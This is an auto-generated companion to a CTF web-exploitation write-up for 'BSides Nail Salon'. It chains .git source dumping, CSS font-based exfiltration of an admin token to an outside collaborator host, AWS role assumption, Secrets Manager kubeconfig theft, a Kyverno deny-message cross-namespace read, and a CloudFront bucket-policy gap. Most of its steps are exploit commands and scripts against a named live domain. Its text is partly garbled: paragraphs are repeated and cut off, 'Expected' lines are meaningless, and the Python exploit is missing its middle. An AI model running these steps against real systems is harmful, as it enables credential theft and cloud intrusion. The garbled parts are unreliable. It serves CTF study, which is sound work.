# BSides Nail Salon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A536501FBB509B51`
> Repository: ZebaLive/ctf-writeups
> Original path: docs/2026/bsides-vilnius/web/nail-salon/writeup.md
> Source: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2026/bsides-vilnius/web/nail-salon/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

A "style our webapp" CSS upload feature feeds attacker CSS into an admin bot's nonce'd block. The CSP forgot to lock font-src, enabling scriptless CSS @font-face/unicode-range exfiltration of a hidden admin token. That token unlocks a debug endpoint leaking AWS keys, which kicks off a long cloud chain: IAM confused-deputy AssumeRole → Secrets Manager → EKS → a Kyverno apiCall+deny-message cross-namespace read → IRSA token minting → an S3 bucket fronted by a CloudFront OAC bucket policy with no aws:SourceArn condition. The final flag is read by standing up an attacker-owned CloudFront distribution that the victim bucket blindly trusts. Target: https://sidenails.com · Account (victim): 522868276897 · Region: us-east-1

## Concept

Reproduce the documented solution for BSides Nail Salon and recover the flag.

## Objective

Reproduce the documented solution for BSides Nail Salon and recover the flag.

## Prerequisites

- curl, git-dumper for source recovery An out-of-band collaborator (interactsh) for the CSS font-exfil oracle The AWS CLI, kubectl, and boto3 Install: pip install git-dumper

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 8/8 snippets parsed; none executed.

## Indicators

- Attack chain
- Step 1: Source recovery via exposed `.git
- Step 1: Source recovery via exposed `.git` (command 2)
- Step 1: Source recovery via exposed `.git` (command 3)

## Tools

curl, python, git

## Phases

### exploitation: Attack chain

Perform the documented Attack chain step.

Documented artifact:
flowchart TD
    A["Exposed .git → source recovery"] --> B["CSS @font-face / unicode-rangeleak 32-char admin token"]
    B --> C["/access?token=… → AWS keys(debug-user)"]
    C -->|"iam:ListRoles + trusting role"| D["AssumeRole internal-debug-role"]
    D -->|"GetSecretValue"| E["Secrets Manager → EKS kubeconfig(SA: low)"]
    E -->|"Kyverno apiCall + deny message"| F["cross-ns read → loot bucket name"]
    F -->|"create serviceaccounts/token"| G["IRSA → low-sa-irsaListBucket but NOT GetObject"]
    G -->|"bucket policy missing aws:SourceArn"| H["Attacker CloudFront OACreads flag.txt"]

### exploitation: Step 1: Source recovery via exposed `.git`

When I first poked at the site, the most interesting thing wasn't the app — it was that the web root served its .git directory. Directory listing was off (/.git/ → 404) and the raw source paths weren't served (/server.js → 404), but the individual Git plumbing files were readable, which is all you need to reconstruct the repo. The plumbing files gave up the metadata: A single initial commit. Since directory listing was disabled, git-dumper walks the objects (it parses HEAD/index/refs and fetches

```bash
for p in /.git/HEAD /.git/config /.git/index /.git/logs/HEAD /.git/refs/heads/main; do
  printf '%-26s ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' "https://sidenails.com$p"
done
# /.git/HEAD               200
# /.git/config             200
# /.git/index              200
# /.git/logs/HEAD          200
# /.git/refs/heads/main    200
```

**Expected:** returns process.

### exploitation: Step 1: Source recovery via exposed `.git` (command 2)

When I first poked at the site, the most interesting thing wasn't the app — it was that the web root served its .git directory. Directory listing was off (/.git/ → 404) and the raw source paths weren't served (/server.js → 404), but the individual Git plumbing files were readable, which is all you need to reconstruct the repo. The plumbing files gave up the metadata: A single initial commit. Since directory listing was disabled, git-dumper walks the objects (it parses HEAD/index/refs and fetches

```bash
curl -s https://sidenails.com/.git/HEAD            # ref: refs/heads/main
curl -s https://sidenails.com/.git/refs/heads/main # 223af001a55d571e95ffa0903e2199cb3d7ea4f8
curl -s https://sidenails.com/.git/logs/HEAD
# 0000... 223af001a55d571e95ffa0903e2199cb3d7ea4f8 Ugnius  ... commit (initial): initial commit
```

**Expected:** returns process.

### exploitation: Step 1: Source recovery via exposed `.git` (command 3)

When I first poked at the site, the most interesting thing wasn't the app — it was that the web root served its .git directory. Directory listing was off (/.git/ → 404) and the raw source paths weren't served (/server.js → 404), but the individual Git plumbing files were readable, which is all you need to reconstruct the repo. The plumbing files gave up the metadata: A single initial commit. Since directory listing was disabled, git-dumper walks the objects (it parses HEAD/index/refs and fetches

```bash
pip install git-dumper
git-dumper https://sidenails.com/.git/ ./loot
cd loot && git checkout .
git ls-files          # admin-bot.js  index.html  server.js
```

**Expected:** returns process.

### exfiltration: Step 2: Leak the admin token via CSS font exfiltration

The "aha": I control CSS that renders next to a hidden secret, scripts are blocked by CSP, img-src is 'self'… but font-src 'self' * is wide open. Webfonts are an oracle. Two CSP gaps make the scriptless leak work: img-src 'self' blocks image-based exfil, but font-src 'self' * allows fonts from any origin → webfont loads become the signal. Our CSS runs in a nonce'd block, and the token node is display:none via the class rule .d-<REDACTED_FLAG>. An ID selector (#adminToken, specificit

```python
#!/usr/bin/env python3
# Step 1 solve: leak the sorted admin token via CSS @font-face/unicode-range.
# OOB capture done with interactsh (any wildcard HTTP collaborator works).
import re, time, requests, subprocess, json

TARGET = "https://sidenails.com/api/submit"
DICT   = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
# Your interactsh/collaborator correlation domain (one wildcard cert level: *.):
CID    = "d8ealc2c1a9j62oqf3dgpnmgk3w1y1iqo.o.zeba.dev"   #  "Admin bot is reviewing it now."
time.sleep(20)                               # bot renders ~7s + queue latency

# Pull captured callbacks (here: read interactsh-client -json -o log).
present = set()
for line in open("/tmp/interactsh.log"):
    for i in re.findall(r"GET /x\?i=(\d+)", line):
        present.add(int(i))

token = "".join(sorted(DICT[i] for i in present))   # server does .sort() too
print(f"present chars ({len(present)}):", token)
assert len(token) == 32, "expected 32-char token"
print("ADMIN_TOKEN =", token)
```

**Expected:** reveal it — and hidden text loads no fonts.

### exfiltration: Step 2: Leak the admin token via CSS font exfiltration (command 2)

The "aha": I control CSS that renders next to a hidden secret, scripts are blocked by CSP, img-src is 'self'… but font-src 'self' * is wide open. Webfonts are an oracle. Two CSP gaps make the scriptless leak work: img-src 'self' blocks image-based exfil, but font-src 'self' * allows fonts from any origin → webfont loads become the signal. Our CSS runs in a nonce'd block, and the token node is display:none via the class rule .d-<REDACTED_FLAG>. An ID selector (#adminToken, specificit

Documented artifact:
submit: 200 {'message': 'Submission received! Admin bot is reviewing it now.'}
present chars (32): 1456CDFGHIJKLMNOPRWXYZabcdfgijkq
ADMIN_TOKEN = 1456CDFGHIJKLMNOPRWXYZabcdfgijkq

**Expected:** reveal it — and hidden text loads no fonts.

### analysis: Step 3: Trade the token for AWS credentials

The recovered source told me exactly what the token was for — the /access debug endpoint:

```bash
curl -s "https://sidenails.com/access?token=<REDACTED_SECRET>"
# DEBUG USER ACCESS
# ACCESS-KEY: AKIA‹redacted-access-key-id›
# SECRET-KEY: ‹redacted-secret-access-key›
# REGION: us-east-1
```

### analysis: Step 3: Trade the token for AWS credentials (command 2)

The recovered source told me exactly what the token was for — the /access debug endpoint:

```bash
export AWS_ACCESS_KEY_ID=AKIA‹redacted-access-key-id›
export AWS_SECRET_ACCESS_KEY=‹redacted-secret-access-key›
export AWS_DEFAULT_REGION=us-east-1
aws sts get-caller-identity            # arn: iam::522868276897:user/debug-user
```

### analysis: Step 4: IAM confused-deputy — assume `internal-debug-role`

debug-user couldn't read its own policies, but iam:ListRoles was allowed — and listing roles surfaced internal-debug-role, whose trust policy explicitly trusts user/debug-user. That's a confused deputy: the low-privilege user I already had is named as a trusted principal of a higher-privilege role.

```bash
aws iam list-roles --query "Roles[?RoleName=='internal-debug-role'].AssumeRolePolicyDocument"
# Principal: {"AWS":"arn:aws:iam::522868276897:user/debug-user"}, Action: sts:AssumeRole

eval $(aws sts assume-role \
  --role-arn arn:aws:iam::522868276897:role/internal-debug-role \
  --role-session-name pwn \
  --query 'Credentials.[`export AWS_ACCESS_KEY_ID=`+AccessKeyId,
           `export AWS_SECRET_ACCESS_KEY=`+SecretAccessKey,
           `export AWS_SESSION_TOKEN=`+SessionToken]' --output text | tr "\t" "\n")
```

### analysis: Step 5: Secrets Manager → EKS kubeconfig

The new role could secretsmanager:ListSecrets/GetSecretValue: The secret was a kubeconfig for EKS cluster breached, authenticated as service account system:serviceaccount:default:low — plus a note that the admin's sensitive notes configmap in the restricted namespace had been "breached". That told me where the next flag-shaped thing lived.

```bash
aws secretsmanager list-secrets --query 'SecretList[].Name'      # kubeconfig-access-5287
aws secretsmanager get-secret-value --secret-id kubeconfig-access-5287 \
    --query SecretString --output text > kubeconfig.yaml
```

### privilege_escalation: Step 6: Kubernetes privesc — Kyverno apiCall + deny-message exfiltration

low's RBAC was tiny but, as it turned out, lethal: Reading the namespaced Kyverno Policy objects in default revealed cross-ns-exfil — a policy whose context.apiCall is executed by Kyverno's privileged service account, with the target path taken from the triggering object's annotations, and whose deny message *echoes the fetched data back*: low can create configmaps, so I created one annotated to point Kyverno at the restricted configmap. The admission denial returned the data — and the trick is

Documented artifact:
configmaps                 [create]            # in default ns
serviceaccounts/token      [create]  (low)     # can mint its own OIDC tokens
policies.kyverno.io        [get list]
namespaces                 [list]

**Expected:** revealed cross-ns-exfil — a policy whose context.

### privilege_escalation: Step 6: Kubernetes privesc — Kyverno apiCall + deny-message exfiltration (command 2)

low's RBAC was tiny but, as it turned out, lethal: Reading the namespaced Kyverno Policy objects in default revealed cross-ns-exfil — a policy whose context.apiCall is executed by Kyverno's privileged service account, with the target path taken from the triggering object's annotations, and whose deny message *echoes the fetched data back*: low can create configmaps, so I created one annotated to point Kyverno at the restricted configmap. The admission denial returned the data — and the trick is

Documented artifact:
# A validate policy whose context.apiCall is executed by Kyverno's PRIVILEGED SA,
# with the target path taken from the triggering object's annotations, and whose
# deny message echoes the fetched data:
rules:
- name: lconfig
  match: { resources: { kinds: [ConfigMap] } }
  context:
  - name: ldata
    apiCall:
      urlPath: /api/v1/namespaces/{{request.object.metadata.annotations.target_ns}}/configmaps/{{request.object.metadata.annotations.target_name}}
      jmesPath: data."notes.txt"
  validate:
    deny: {}                       # always deny
    message: 'DATA: {{ldata}}'     # ...and leak the data in the error
  validationFailureAction: Enforce

**Expected:** revealed cross-ns-exfil — a policy whose context.

## Lessons Learned

- CSP: font-src * is an exfil channel; webfonts with unicode-range leak text character-by-character even with img-src 'self' and no JS. Lock font sources and don't render secrets in the same DOM as untrusted CSS.
- IAM: don't let a low-trust user be a Principal in a privileged role's trust policy (confused deputy). Don't store live kubeconfigs in Secrets Manager reachable by debug roles.
- Kyverno: policies whose apiCall paths are built from user-controlled fields and whose deny message echoes fetched data turn the policy engine's privileged SA into a universal read primitive.
- EKS/IRSA: serviceaccounts/token create lets a pod mint OIDC tokens and assume its IRSA role — scope IRSA role permissions tightly.
- S3 + CloudFront OAC: always constrain the cloudfront.amazonaws.com bucket-policy grant with aws:SourceArn (the distribution ARN). Without it the bucket is readable by anyone's distribution — exactly what the flag says.

## Source

- Repository: `ZebaLive/ctf-writeups`
- Path: `docs/2026/bsides-vilnius/web/nail-salon/writeup.md`
- Commit: `dbf15d82f8ec91bab6a2e1198691d8cfe38a7516`
- URL: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2026/bsides-vilnius/web/nail-salon/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
